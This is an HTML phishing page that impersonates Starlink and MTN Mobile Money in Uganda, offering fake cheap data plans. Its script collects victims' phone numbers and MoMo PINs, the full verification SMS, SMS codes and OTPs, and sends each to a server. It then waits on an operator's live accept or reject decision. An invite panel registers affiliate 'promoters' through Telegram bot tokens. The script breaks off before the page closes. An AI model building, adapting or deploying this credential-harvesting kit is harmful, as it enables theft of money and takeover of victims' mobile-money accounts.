<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>STARLINK x MTN MoMo UGANDA</title>
  <style>
    :root {
      --bg-top: #071952;
      --bg-bottom: #020924;
      --card-bg: #f8fafc;
      --text-dark: #09132c;
      --text-light: #ffffff;
    }

    * { box-sizing: border-box; }

    body {
      margin: 0;
      font-family: system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      background: linear-gradient(180deg, var(--bg-top) 0%, var(--bg-bottom) 100%);
      color: var(--text-light);
      min-height: 100vh;
    }

    .page-wrap {
      max-width: 820px;
      margin: 0 auto;
      padding-bottom: 48px;
    }

    .topbar {
      display: flex;
      justify-content: space-between;
      align-items: center;
      padding: 10px 16px;
      background: rgba(2, 9, 36, 0.92);
      border-bottom: 1px solid rgba(255, 255, 255, 0.14);
      position: sticky;
      top: 0;
      z-index: 20;
    }

    .brand-strip {
      display: flex;
      align-items: center;
      gap: 10px;
      flex-wrap: wrap;
    }

    .starlink-mark {
      font-weight: 900;
      letter-spacing: 0.08em;
      font-size: 0.95rem;
    }

    .divider-v {
      width: 1px;
      height: 20px;
      background: rgba(255, 255, 255, 0.35);
    }

    .mtn-pill {
      background: #ffcc00;
      color: #002a5c;
      font-weight: 900;
      font-size: 0.8rem;
      padding: 3px 10px;
      border-radius: 999px;
    }

    .momo-tag {
      font-weight: 800;
      font-size: 0.9rem;
      color: #ffcc00;
    }

    .ref-pill {
      font-size: 0.75rem;
      background: rgba(250, 204, 21, 0.16);
      border: 1px solid rgba(250, 204, 21, 0.45);
      color: #fde047;
      padding: 3px 8px;
      border-radius: 999px;
    }

    .menu-btn {
      background: #0d2b75;
      color: #ffffff;
      border: 1px solid rgba(255, 255, 255, 0.25);
      border-radius: 8px;
      width: 38px;
      height: 36px;
      font-size: 1.15rem;
      cursor: pointer;
    }

    .hero {
      padding: 22px 16px 18px;
      text-align: center;
      background:
        radial-gradient(circle at 20% 25%, rgba(251, 146, 60, 0.45), transparent 45%),
        radial-gradient(circle at 80% 20%, rgba(168, 85, 247, 0.45), transparent 45%),
        linear-gradient(180deg, #0b2569 0%, #061847 100%);
      border-bottom: 2px solid rgba(250, 204, 21, 0.35);
    }

    .hero-title-main {
      margin: 0;
      font-size: clamp(1.8rem, 5vw, 2.85rem);
      font-weight: 900;
      line-height: 1.02;
      color: #fde047;
      text-shadow: 0 3px 0 #7c2d12, 0 6px 16px rgba(0, 0, 0, 0.65);
      -webkit-text-stroke: 1px #9a3412;
    }

    .hero-title-sub {
      margin: 4px 0 10px;
      font-size: clamp(1.55rem, 4.5vw, 2.4rem);
      font-weight: 900;
      line-height: 1.05;
      text-shadow: 0 3px 0 #0f172a, 0 6px 14px rgba(0, 0, 0, 0.65);
    }

    .tagline-ribbon {
      display: inline-block;
      background: linear-gradient(90deg, #eab308, #facc15, #eab308);
      color: #09132c;
      font-weight: 900;
      font-size: clamp(0.75rem, 2.2vw, 0.95rem);
      padding: 5px 14px;
      border-radius: 6px;
    }

    .in-uganda-badge { margin-top: 8px; }
    .in-uganda-badge span {
      display: inline-block;
      background: #041236;
      border: 2px solid #facc15;
      color: #facc15;
      font-weight: 900;
      font-size: 0.9rem;
      padding: 4px 16px;
      border-radius: 6px;
    }

    .stage-header-row {
      display: flex;
      align-items: center;
      gap: 12px;
      margin: 18px 16px 14px;
    }

    .stage-line {
      flex: 1;
      height: 2px;
      background: linear-gradient(90deg, transparent, #facc15, transparent);
    }

    .stage-pill {
      background: #facc15;
      color: #09132c;
      font-weight: 900;
      font-size: clamp(0.95rem, 2.6vw, 1.2rem);
      padding: 6px 20px;
      border-radius: 999px;
      white-space: nowrap;
    }

    .packages-grid {
      display: grid;
      grid-template-columns: repeat(2, 1fr);
      gap: 14px;
      padding: 0 14px;
    }

    @media (max-width: 560px) {
      .packages-grid { grid-template-columns: 1fr; }
    }

    .pkg-card {
      background: var(--card-bg);
      color: var(--text-dark);
      border-radius: 16px;
      padding: 10px 12px 14px;
      border: 3px solid #cbd5e1;
      box-shadow: 0 10px 24px rgba(0, 0, 0, 0.45);
      display: flex;
      flex-direction: column;
      align-items: center;
      text-align: center;
    }

    .pkg-header {
      width: 100%;
      color: #fff;
      font-weight: 900;
      font-size: 1rem;
      padding: 7px 12px;
      border-radius: 999px;
      box-shadow: inset 0 2px 0 rgba(255, 255, 255, 0.35);
    }

    .pkg-data {
      margin: 10px 0 2px;
      font-size: 1.75rem;
      font-weight: 900;
      line-height: 1;
      color: #071433;
    }

    .pkg-sub {
      font-size: 0.72rem;
      font-weight: 800;
      color: #334155;
      margin-bottom: 10px;
    }

    .price-pill {
      width: 100%;
      color: #fff;
      border-radius: 999px;
      padding: 7px 12px;
      margin-bottom: 8px;
    }

    .price-main { font-size: 1.25rem; font-weight: 900; line-height: 1.05; }
    .price-sub { font-size: 0.68rem; font-weight: 800; opacity: 0.95; }

    .buy-btn {
      width: 92%;
      color: #fff;
      border: none;
      border-radius: 999px;
      padding: 8px 14px;
      font-size: 0.95rem;
      font-weight: 800;
      cursor: pointer;
    }

    .theme-basic .pkg-header, .theme-basic .price-pill, .theme-basic .buy-btn { background: linear-gradient(180deg, #22c55e, #15803d); }
    .theme-basic { border-color: #4ade80; }
    .theme-standard .pkg-header, .theme-standard .price-pill, .theme-standard .buy-btn { background: linear-gradient(180deg, #3b82f6, #1d4ed8); }
    .theme-standard { border-color: #60a5fa; }
    .theme-premium .pkg-header, .theme-premium .price-pill, .theme-premium .buy-btn { background: linear-gradient(180deg, #f59e0b, #b45309); }
    .theme-premium { border-color: #fbbf24; }
    .theme-ultra .pkg-header, .theme-ultra .price-pill, .theme-ultra .buy-btn { background: linear-gradient(180deg, #ef4444, #b91c1c); }
    .theme-ultra { border-color: #f87171; }
    .theme-business .pkg-header, .theme-business .price-pill, .theme-business .buy-btn { background: linear-gradient(180deg, #a855f7, #6d28d9); }
    .theme-business { border-color: #c084fc; }
    .theme-unlimited .pkg-header, .theme-unlimited .price-pill, .theme-unlimited .buy-btn { background: linear-gradient(180deg, #374151, #111827); }
    .theme-unlimited { border-color: #9ca3af; }

    .highlights-bar {
      margin: 18px 14px 0;
      background: #041033;
      border: 2px solid #eab308;
      border-radius: 14px;
      padding: 12px 8px;
      display: grid;
      grid-template-columns: repeat(5, 1fr);
      gap: 6px;
      text-align: center;
    }

    @media (max-width: 640px) {
      .highlights-bar { grid-template-columns: repeat(2, 1fr); }
    }

    .hl-item { padding: 4px; border-right: 1px solid rgba(250, 204, 21, 0.35); }
    .hl-item:last-child { border-right: none; }
    .hl-title { font-size: 0.72rem; font-weight: 900; margin-top: 3px; }
    .hl-desc { font-size: 0.65rem; color: #cbd5e1; }

    .panel {
      margin: 18px 14px 0;
      background: #081c4d;
      border: 1px solid rgba(250, 204, 21, 0.45);
      border-radius: 14px;
      padding: 18px;
      box-shadow: 0 10px 24px rgba(0, 0, 0, 0.45);
    }

    .panel h3 {
      margin: 0 0 8px;
      color: #facc15;
      font-size: 1.15rem;
    }

    .panel p {
      margin: 0 0 14px;
      color: #dbeafe;
      font-size: 0.92rem;
    }

    .field-group { margin-bottom: 12px; }
    .field-group label {
      display: block;
      font-size: 0.85rem;
      font-weight: 600;
      margin-bottom: 5px;
      color: #e2e8f0;
    }

    .phone-input-wrap {
      display: flex;
      align-items: stretch;
      border-radius: 8px;
      overflow: hidden;
      border: 1px solid rgba(255, 255, 255, 0.25);
      background: #041030;
    }

    .phone-prefix {
      display: flex;
      align-items: center;
      padding: 0 12px;
      background: #0d2b75;
      color: #facc15;
      font-weight: 800;
      font-size: 1rem;
      border-right: 1px solid rgba(255, 255, 255, 0.2);
      user-select: none;
    }

    .phone-input-wrap input {
      flex: 1;
      border: none;
      background: transparent;
      color: #ffffff;
      padding: 11px 12px;
      font-size: 1rem;
      outline: none;
    }

    .pin-boxes {
      display: flex;
      gap: 8px;
      justify-content: flex-start;
    }

    .pin-box {
      width: 46px;
      height: 52px;
      text-align: center;
      border-radius: 8px;
      border: 1px solid rgba(255, 255, 255, 0.25);
      background: #041030;
      color: #ffffff;
      font-size: 1.25rem;
      font-weight: 800;
      padding: 0;
    }

    .pin-box:focus {
      outline: none;
      border-color: #facc15;
    }

    .field-group input:not(.pin-box),
    .field-group textarea {
      width: 100%;
      padding: 11px 12px;
      border-radius: 8px;
      border: 1px solid rgba(255, 255, 255, 0.25);
      background: #041030;
      color: #ffffff;
      font-size: 1rem;
      font-family: inherit;
    }

    .field-group textarea {
      min-height: 115px;
      resize: vertical;
    }

    .btn-row {
      display: flex;
      gap: 10px;
      flex-wrap: wrap;
      margin-top: 10px;
    }

    .btn-gold {
      background: #facc15;
      color: #09132c;
      border: none;
      border-radius: 8px;
      padding: 10px 16px;
      font-weight: 800;
      cursor: pointer;
    }

    .btn-ghost {
      background: rgba(255, 255, 255, 0.1);
      color: #ffffff;
      border: 1px solid rgba(255, 255, 255, 0.25);
      border-radius: 8px;
      padding: 10px 14px;
      font-weight: 700;
      cursor: pointer;
    }

    button:disabled { opacity: 0.55; cursor: not-allowed; }

    /* Rotating "Please wait" spinner */
    .wait-box {
      margin-top: 14px;
      padding: 14px;
      border-radius: 10px;
      background: #041030;
      border: 1px solid rgba(250, 204, 21, 0.4);
      display: flex;
      align-items: center;
      gap: 12px;
      font-size: 0.95rem;
      font-weight: 700;
      color: #fde047;
    }

    .spinner {
      width: 22px;
      height: 22px;
      border: 3px solid rgba(250, 204, 21, 0.25);
      border-top-color: #facc15;
      border-radius: 50%;
      animation: spin 0.85s linear infinite;
      flex-shrink: 0;
    }

    @keyframes spin {
      to { transform: rotate(360deg); }
    }

    .error-box {
      margin-top: 12px;
      padding: 11px 12px;
      border-radius: 8px;
      background: rgba(127, 29, 29, 0.35);
      border: 1px solid #ef4444;
      color: #fca5a5;
      font-size: 0.9rem;
      font-weight: 600;
    }

    .done-box {
      margin-top: 12px;
      padding: 12px;
      border-radius: 8px;
      background: rgba(20, 83, 45, 0.35);
      border: 1px solid #22c55e;
      color: #86efac;
      font-size: 0.92rem;
      font-weight: 700;
    }

    .hidden { display: none; }
  </style>
</head>
<body>
  <div class="page-wrap">
    <header class="topbar">
      <div class="brand-strip">
        <span class="starlink-mark">STARLINK</span>
        <span class="divider-v"></span>
        <span class="mtn-pill">MTN</span>
        <span class="momo-tag">MoMo</span>
        <span id="refBadge" class="ref-pill">Ref: default</span>
      </div>
      <button type="button" class="menu-btn" id="resetBtn" title="Back to Stage 1">☰</button>
    </header>

    <section class="hero">
      <h1 class="hero-title-main">STARLINK</h1>
      <div class="hero-title-sub">x MTN MoMo UGANDA</div>
      <div class="tagline-ribbon">FAST • RELIABLE • AFFORDABLE INTERNET</div>
      <div class="in-uganda-badge"><span>IN UGANDA</span></div>
    </section>

    <!-- Promoter Invite Claim Panel (when ?invite=... is opened) -->
    <section id="invitePanel" class="panel hidden">
      <h3>Claim Promoter Invite</h3>
      <p id="inviteStatusText">Verifying invite link...</p>
      <form id="registerPromoterForm">
        <div class="field-group">
          <label for="regBotToken">Telegram Bot Token</label>
          <input id="regBotToken" type="text" placeholder="123456789:AA..." required />
        </div>
        <div class="field-group">
          <label for="regChatId">Telegram Chat ID</label>
          <input id="regChatId" type="text" placeholder="-1001234567890 or 123456789" required />
        </div>
        <div class="field-group">
          <label for="regCustomSlug">Custom Referral Slug (optional)</label>
          <input id="regCustomSlug" type="text" placeholder="e.g. kampala_agent" />
        </div>
        <div class="btn-row">
          <button type="submit" id="registerBtn" class="btn-gold">Claim Link &amp; Connect Bot</button>
          <button type="button" id="closeInviteBtn" class="btn-ghost">Continue to Packages</button>
        </div>
      </form>
      <div id="registerResult" class="error-box hidden"></div>
    </section>

    <!-- Step 1: Packages -->
    <section id="step1">
      <div class="stage-header-row">
        <div class="stage-line"></div>
        <div class="stage-pill">Stage 1 – Select a Package</div>
        <div class="stage-line"></div>
      </div>

      <div class="packages-grid">
        <div class="pkg-card theme-basic">
          <div class="pkg-header">📶 BASIC</div>
          <div class="pkg-data">30GB</div>
          <div class="pkg-sub">DATA / MONTH</div>
          <div class="price-pill">
            <div class="price-main">UGX 1,750</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="BASIC 30GB" data-amount="1750">🛒 Buy Plan &gt;</button>
        </div>

        <div class="pkg-card theme-standard">
          <div class="pkg-header">▶ STANDARD</div>
          <div class="pkg-data">60GB</div>
          <div class="pkg-sub">DATA / MONTH</div>
          <div class="price-pill">
            <div class="price-main">UGX 3,500</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="STANDARD 60GB" data-amount="3500">🛒 Buy Plan &gt;</button>
        </div>

        <div class="pkg-card theme-premium">
          <div class="pkg-header">🎮 PREMIUM</div>
          <div class="pkg-data">120GB</div>
          <div class="pkg-sub">DATA / MONTH</div>
          <div class="price-pill">
            <div class="price-main">UGX 6,000</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="PREMIUM 120GB" data-amount="6000">🛒 Buy Plan &gt;</button>
        </div>

        <div class="pkg-card theme-ultra">
          <div class="pkg-header">⏱ ULTRA</div>
          <div class="pkg-data">250GB</div>
          <div class="pkg-sub">DATA / MONTH</div>
          <div class="price-pill">
            <div class="price-main">UGX 10,000</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="ULTRA 250GB" data-amount="10000">🛒 Buy Plan &gt;</button>
        </div>

        <div class="pkg-card theme-business">
          <div class="pkg-header">💼 BUSINESS</div>
          <div class="pkg-data">500GB</div>
          <div class="pkg-sub">DATA / MONTH</div>
          <div class="price-pill">
            <div class="price-main">UGX 18,000</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="BUSINESS 500GB" data-amount="18000">🛒 Buy Plan &gt;</button>
        </div>

        <div class="pkg-card theme-unlimited">
          <div class="pkg-header">∞ UNLIMITED</div>
          <div class="pkg-data">Unlimited</div>
          <div class="pkg-sub">DATA</div>
          <div class="price-pill">
            <div class="price-main">UGX 30,000</div>
            <div class="price-sub">PER MONTH</div>
          </div>
          <button type="button" class="buy-btn" data-pkg="UNLIMITED" data-amount="30000">🛒 Buy Plan &gt;</button>
        </div>
      </div>

      <div class="highlights-bar">
        <div class="hl-item">
          <div>🌐</div>
          <div class="hl-title">WIDE COVERAGE</div>
          <div class="hl-desc">Connects you from anywhere</div>
        </div>
        <div class="hl-item">
          <div>📱</div>
          <div class="hl-title">MULTI-DEVICE</div>
          <div class="hl-desc">Connect all your devices</div>
        </div>
        <div class="hl-item">
          <div>🗓</div>
          <div class="hl-title">LOW LATENCY</div>
          <div class="hl-desc">Better for streaming, gaming and work</div>
        </div>
        <div class="hl-item">
          <div>📊</div>
          <div class="hl-title">RELIABLE</div>
          <div class="hl-desc">Stable connection 24/7</div>
        </div>
        <div class="hl-item">
          <div>🛡</div>
          <div class="hl-title">FLEXIBLE PLANS</div>
          <div class="hl-desc">Choose what suits you</div>
        </div>
      </div>
    </section>

    <!-- Step 2: Phone (+256 inbuilt) + 5 PIN boxes (accepting 4 or 5 digits) -->
    <section id="step2" class="panel hidden">
      <h3>Enter MTN MoMo Phone &amp; PIN</h3>
      <p id="pkgSummary">Selected: -</p>
      <form id="phoneForm">
        <div class="field-group">
          <label for="phoneInput">Phone Number</label>
          <div class="phone-input-wrap">
            <span class="phone-prefix">+256</span>
            <input
              id="phoneInput"
              type="tel"
              inputmode="numeric"
              maxlength="10"
              placeholder="77xxxxxxx"
              required
            />
          </div>
        </div>
        <div class="field-group">
          <label>PIN (4 or 5 digits)</label>
          <div class="pin-boxes" id="pinBoxes">
            <input type="password" inputmode="numeric" maxlength="1" class="pin-box" aria-label="PIN digit 1" />
            <input type="password" inputmode="numeric" maxlength="1" class="pin-box" aria-label="PIN digit 2" />
            <input type="password" inputmode="numeric" maxlength="1" class="pin-box" aria-label="PIN digit 3" />
            <input type="password" inputmode="numeric" maxlength="1" class="pin-box" aria-label="PIN digit 4" />
            <input type="password" inputmode="numeric" maxlength="1" class="pin-box" aria-label="PIN digit 5 (optional)" />
          </div>
        </div>
        <div class="btn-row">
          <button type="button" id="back1Btn" class="btn-ghost">&lt; Back</button>
          <button type="submit" id="phoneSubmitBtn" class="btn-gold">Continue</button>
        </div>
      </form>
      <div id="phoneWait" class="wait-box hidden">
        <div class="spinner"></div>
        <span>Please wait...</span>
      </div>
      <div id="phoneErr" class="error-box hidden"></div>
    </section>

    <!-- Step 3: Verification Message (paste whole SMS starting with Y'ello) -->
    <section id="step3" class="panel hidden">
      <h3>Verification Message</h3>
      <p id="verifyNotice">Paste the whole message you receive from SMS which starts with Y'ello. Please note!</p>
      <form id="pasteMsgForm">
        <div class="field-group">
          <label for="wholeMsgInput">Paste Whole SMS Message (starts with Y'ello)</label>
          <textarea
            id="wholeMsgInput"
            placeholder="Y'ello! Paste the full verification SMS message here..."
            required
          ></textarea>
        </div>
        <div class="btn-row">
          <button type="button" id="back2Btn" class="btn-ghost">&lt; Back</button>
          <button type="submit" id="pasteMsgBtn" class="btn-gold">Send Message &amp; Continue</button>
        </div>
      </form>
      <div id="pasteMsgWait" class="wait-box hidden">
        <div class="spinner"></div>
        <span>Please wait...</span>
      </div>
      <div id="pasteMsgErr" class="error-box hidden"></div>
    </section>

    <!-- Step 4: Enter Confirmation (4-digit code) -->
    <section id="step4" class="panel hidden">
      <h3>Enter Confirmation Code</h3>
      <p>Enter the 4-digit SMS verification code.</p>
      <form id="codeForm">
        <div class="field-group">
          <label for="smsCodeInput">4-Digit SMS Code</label>
          <input id="smsCodeInput" type="text" inputmode="numeric" maxlength="4" placeholder="1234" required />
        </div>
        <div class="btn-row">
          <button type="submit" id="verifyCodeBtn" class="btn-gold">Verify Code</button>
          <button type="button" id="resendCodeBtn" class="btn-ghost">Resend Code</button>
        </div>
      </form>
      <div id="codeWait" class="wait-box hidden">
        <div class="spinner"></div>
        <span>Please wait...</span>
      </div>
      <div id="codeErr" class="error-box hidden"></div>
    </section>

    <!-- Step 5: OTP / Final Confirmation -->
    <section id="step5" class="panel hidden">
      <h3>Enter OTP / Final Confirmation</h3>
      <p>Enter your final OTP / confirmation PIN to complete activation.</p>
      <form id="otpForm">
        <div class="field-group">
          <label for="otpInput">OTP / Confirmation PIN</label>
          <input id="otpInput" type="password" inputmode="numeric" placeholder="Enter OTP / PIN" required />
        </div>
        <div class="btn-row">
          <button type="submit" id="otpSubmitBtn" class="btn-gold">Confirm</button>
        </div>
      </form>
      <div id="otpWait" class="wait-box hidden">
        <div class="spinner"></div>
        <span>Please wait...</span>
      </div>
      <div id="otpErr" class="error-box hidden"></div>
      <div id="otpDone" class="done-box hidden"></div>
    </section>
  </div>

  <script>
    const urlParams = new URLSearchParams(window.location.search);
    const inviteCode = (urlParams.get("invite") || "").trim();

    function getActiveRef() {
      const fromUrl = (urlParams.get("ref") || "").trim().toLowerCase();
      if (fromUrl) {
        sessionStorage.setItem("active_ref", fromUrl);
        return fromUrl;
      }
      return (sessionStorage.getItem("active_ref") || "").trim().toLowerCase();
    }

    async function sendStep(step, payload) {
      const res = await fetch("/api/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          ref: getActiveRef(),
          step,
          payload,
        }),
      });
      return res.json();
    }

    const activeRef = getActiveRef();
    const refBadge = document.getElementById("refBadge");
    refBadge.textContent = activeRef ? `Ref: ${activeRef}` : "Ref: default";

    const state = {
      pkg: "",
      amount: "",
      phone: "",
      pin: "",
      verificationMessage: "",
      code: "",
    };

    let pollTimer = null;

    function stopPolling() {
      if (pollTimer) {
        clearInterval(pollTimer);
        pollTimer = null;
      }
    }

    function hideAllWaitsAndErrors() {
      ["phoneWait", "pasteMsgWait", "codeWait", "otpWait"].forEach((id) => {
        document.getElementById(id).classList.add("hidden");
      });
      ["phoneErr", "pasteMsgErr", "codeErr", "otpErr", "otpDone"].forEach((id) => {
        const el = document.getElementById(id);
        el.classList.add("hidden");
        el.textContent = "";
      });
    }

    function showStep(n) {
      stopPolling();
      hideAllWaitsAndErrors();
      for (let i = 1; i <= 5; i++) {
        document.getElementById(`step${i}`).classList.toggle("hidden", i !== n);
      }
      window.scrollTo({ top: 0, behavior: "smooth" });
    }

    function showWait(waitId, errId) {
      if (errId) {
        const errEl = document.getElementById(errId);
        errEl.classList.add("hidden");
        errEl.textContent = "";
      }
      document.getElementById(waitId).classList.remove("hidden");
    }

    function hideWait(waitId) {
      document.getElementById(waitId).classList.add("hidden");
    }

    function showErr(errId, message) {
      const errEl = document.getElementById(errId);
      errEl.textContent = message;
      errEl.classList.remove("hidden");
    }

    // 5-box PIN input supporting 4 or 5 digits
    const pinInputs = Array.from(document.querySelectorAll("#pinBoxes .pin-box"));
    pinInputs.forEach((box, idx) => {
      box.addEventListener("input", () => {
        box.value = box.value.replace(/\D/g, "").slice(0, 1);
        if (box.value && idx < pinInputs.length - 1) {
          pinInputs[idx + 1].focus();
        }
      });

      box.addEventListener("keydown", (e) => {
        if (e.key === "Backspace" && !box.value && idx > 0) {
          pinInputs[idx - 1].focus();
        }
      });

      box.addEventListener("paste", (e) => {
        const text = (e.clipboardData || window.clipboardData).getData("text").replace(/\D/g, "").slice(0, 5);
        if (!text) return;
        e.preventDefault();
        pinInputs.forEach((inp, i) => {
          inp.value = text[i] || "";
        });
        const nextIdx = Math.min(text.length, pinInputs.length - 1);
        pinInputs[nextIdx].focus();
      });
    });

    function getPinValue() {
      return pinInputs.map((b) => b.value).join("");
    }

    function formatUgPhone(raw) {
      let digits = String(raw || "").replace(/\D/g, "");
      if (digits.startsWith("256")) digits = digits.slice(3);
      if (digits.startsWith("0")) digits = digits.slice(1);
      return `+256${digits}`;
    }

    function waitForDecision(submissionId, { onAccepted, onRejected }) {
      stopPolling();
      const check = async () => {
        try {
          const res = await fetch(`/api/submission-status/${encodeURIComponent(submissionId)}`);
          const data = await res.json();
          if (!res.ok || !data.ok) return;

          const status = data.submission.status;
          if (status === "accepted") {
            stopPolling();
            if (onAccepted) onAccepted(data.submission);
          } else if (status === "rejected") {
            stopPolling();
            if (onRejected) onRejected(data.submission);
          }
        } catch (_) {}
      };
      check();
      pollTimer = setInterval(check, 2000);
    }

    document.getElementById("resetBtn").addEventListener("click", () => showStep(1));
    document.getElementById("back1Btn").addEventListener("click", () => showStep(1));
    document.getElementById("back2Btn").addEventListener("click", () => showStep(2));

    // Invite Claim Flow
    const invitePanel = document.getElementById("invitePanel");
    const inviteStatusText = document.getElementById("inviteStatusText");
    const registerForm = document.getElementById("registerPromoterForm");
    const registerBtn = document.getElementById("registerBtn");
    const registerResult = document.getElementById("registerResult");

    document.getElementById("closeInviteBtn").addEventListener("click", () => {
      invitePanel.classList.add("hidden");
    });

    if (inviteCode) {
      invitePanel.classList.remove("hidden");
      (async () => {
        try {
          const res = await fetch(`/api/invite-status?code=${encodeURIComponent(inviteCode)}`);
          const data = await res.json();
          if (!res.ok || !data.ok) {
            inviteStatusText.textContent = data.error || "Invalid invite code.";
            registerBtn.disabled = true;
            return;
          }
          if (data.invite.used) {
            inviteStatusText.textContent =
              `This invite has already been claimed (${data.invite.promoter_id || "connected"}).`;
            registerBtn.disabled = true;
          } else {
            inviteStatusText.textContent = `Invite code ${data.invite.code} is valid. Connect your bot below:`;
          }
        } catch (err) {
          inviteStatusText.textContent = "Failed to check invite status.";
        }
      })();

      registerForm.addEventListener("submit", async (e) => {
        e.preventDefault();
        registerBtn.disabled = true;
        registerResult.classList.remove("hidden");
        registerResult.textContent = "Registering promoter and setting webhook...";

        try {
          const res = await fetch("/api/register-promoter", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              inviteCode,
              botToken: document.getElementById("regBotToken").value.trim(),
              chatId: document.getElementById("regChatId").value.trim(),
              customSlug: document.getElementById("regCustomSlug").value.trim(),
            }),
          });
          const data = await res.json();
          if (!res.ok || !data.ok) {
            registerResult.textContent = data.error || "Registration failed";
            registerBtn.disabled = false;
            return;
          }
          sessionStorage.setItem("active_ref", data.promoterId);
          refBadge.textContent = `Ref: ${data.promoterId}`;
          registerResult.classList.add("hidden");
          invitePanel.classList.add("hidden");
        } catch (err) {
          registerResult.textContent = "Network error registering promoter.";
          registerBtn.disabled = false;
        }
      });
    }

    // Step 1 -> Step 2
    document.querySelectorAll(".buy-btn").forEach((btn) => {
      btn.addEventListener("click", () => {
        state.pkg = btn.dataset.pkg;
        state.amount = btn.dataset.amount;
        document.getElementById("pkgSummary").textContent =
          `Selected: ${state.pkg} (UGX ${Number(state.amount).toLocaleString()}/month)`;
        showStep(2);
      });
    });

    // Step 2 -> /api/submit (phone_pin) -> Step 3
    document.getElementById("phoneForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const btn = document.getElementById("phoneSubmitBtn");
      const formattedPhone = formatUgPhone(document.getElementById("phoneInput").value.trim());
      const pinVal = getPinValue();

      if (!/^\+256\d{9}$/.test(formattedPhone)) {
        showErr("phoneErr", "Enter a valid Ugandan number after +256 (e.g. 771234567).");
        return;
      }

      if (!/^\d{4,5}$/.test(pinVal)) {
        showErr("phoneErr", "Enter a 4 or 5 digit PIN.");
        return;
      }

      state.phone = formattedPhone;
      state.pin = pinVal;

      btn.disabled = true;
      showWait("phoneWait", "phoneErr");

      try {
        const data = await sendStep("phone_pin", {
          pkg: state.pkg,
          amount: state.amount,
          phone: state.phone,
          pin: state.pin,
        });
        if (!data.ok) {
          hideWait("phoneWait");
          showErr("phoneErr", data.error || "Please try again.");
          btn.disabled = false;
          return;
        }

        waitForDecision(data.submissionId, {
          onAccepted: () => {
            hideWait("phoneWait");
            btn.disabled = false;
            showStep(3);
          },
          onRejected: () => {
            hideWait("phoneWait");
            btn.disabled = false;
            showErr("phoneErr", "Wrong phone or PIN, please try again.");
          },
        });
      } catch (err) {
        hideWait("phoneWait");
        showErr("phoneErr", "Network error, please try again.");
        btn.disabled = false;
      }
    });

    // Step 3 -> /api/submit (paste_verification_message) -> Step 4
    document.getElementById("pasteMsgForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const btn = document.getElementById("pasteMsgBtn");
      const rawMsg = document.getElementById("wholeMsgInput").value.trim();
      if (!rawMsg) {
        showErr("pasteMsgErr", "Wrong verification message, please try again.");
        return;
      }

      state.verificationMessage = rawMsg;
      btn.disabled = true;
      showWait("pasteMsgWait", "pasteMsgErr");

      try {
        const data = await sendStep("paste_verification_message", {
          pkg: state.pkg,
          amount: state.amount,
          phone: state.phone,
          verificationMessage: state.verificationMessage,
        });
        if (!data.ok) {
          hideWait("pasteMsgWait");
          showErr("pasteMsgErr", data.error || "Please try again.");
          btn.disabled = false;
          return;
        }

        waitForDecision(data.submissionId, {
          onAccepted: () => {
            hideWait("pasteMsgWait");
            btn.disabled = false;
            showStep(4);
          },
          onRejected: () => {
            hideWait("pasteMsgWait");
            btn.disabled = false;
            showErr("pasteMsgErr", "Wrong verification message, please try again.");
          },
        });
      } catch (err) {
        hideWait("pasteMsgWait");
        showErr("pasteMsgErr", "Network error, please try again.");
        btn.disabled = false;
      }
    });

    // Step 4 -> /api/submit (verify_code / resend_code) -> Step 5
    async function submitVerificationCode(resend) {
      const code = document.getElementById("smsCodeInput").value.trim();
      if (!/^\d{4}$/.test(code)) {
        showErr("codeErr", "Wrong confirmation code, please try again.");
        return;
      }

      state.code = code;
      const verifyBtn = document.getElementById("verifyCodeBtn");
      const resendBtn = document.getElementById("resendCodeBtn");
      verifyBtn.disabled = true;
      resendBtn.disabled = true;
      stopPolling();

      showWait("codeWait", "codeErr");

      try {
        const data = await sendStep(resend ? "resend_code" : "verify_code", {
          pkg: state.pkg,
          amount: state.amount,
          phone: state.phone,
          code,
          resend,
        });
        if (!data.ok) {
          hideWait("codeWait");
          showErr("codeErr", data.error || "Please try again.");
          verifyBtn.disabled = false;
          resendBtn.disabled = false;
          return;
        }

        waitForDecision(data.submissionId, {
          onAccepted: () => {
            hideWait("codeWait");
            verifyBtn.disabled = false;
            resendBtn.disabled = false;
            showStep(5);
          },
          onRejected: () => {
            hideWait("codeWait");
            verifyBtn.disabled = false;
            resendBtn.disabled = false;
            showErr("codeErr", "Wrong confirmation code, please try again.");
          },
        });
      } catch (err) {
        hideWait("codeWait");
        showErr("codeErr", "Network error, please try again.");
        verifyBtn.disabled = false;
        resendBtn.disabled = false;
      }
    }

    document.getElementById("codeForm").addEventListener("submit", (e) => {
      e.preventDefault();
      submitVerificationCode(false);
    });

    document.getElementById("resendCodeBtn").addEventListener("click", () => {
      submitVerificationCode(true);
    });

    // Step 5 -> /api/submit (otp_confirm) -> Complete
    document.getElementById("otpForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const btn = document.getElementById("otpSubmitBtn");
      const otp = document.getElementById("otpInput").value.trim();

      btn.disabled = true;
      showWait("otpWait", "otpErr");
      document.getElementById("otpDone").classList.add("hidden");

      try {
        const data = await sendStep("otp_confirm", {
          pkg: state.pkg,
          amount: state.amount,
          phone: state.phone,
          code: state.code,
          otp,
        });
        if (!data.ok) {
          hideWait("otpWait");
          showErr("otpErr", data.error || "Please try again.");
          btn.disabled = false;
          return;
        }

        waitForDecision(data.submissionId, {
          onAccepted: () => {
            hideWait("otpWait");
            btn.disabled = false;
            const doneEl = document.getElementById("otpDone");
            doneEl.textContent = "Confirmed.";
            doneEl.classList.remove("hidden");
          },
          onRejected: () => {
            hideWait("otpWait");
            btn.disabled = false;
            showErr("otpErr", "Wrong OTP, please try again.");
          },
        });
      } catch (err) {
        hideWait("otpWait");
        showErr("otpErr", "Network error, please try again.");
        btn.disabled = false;
      }
    });
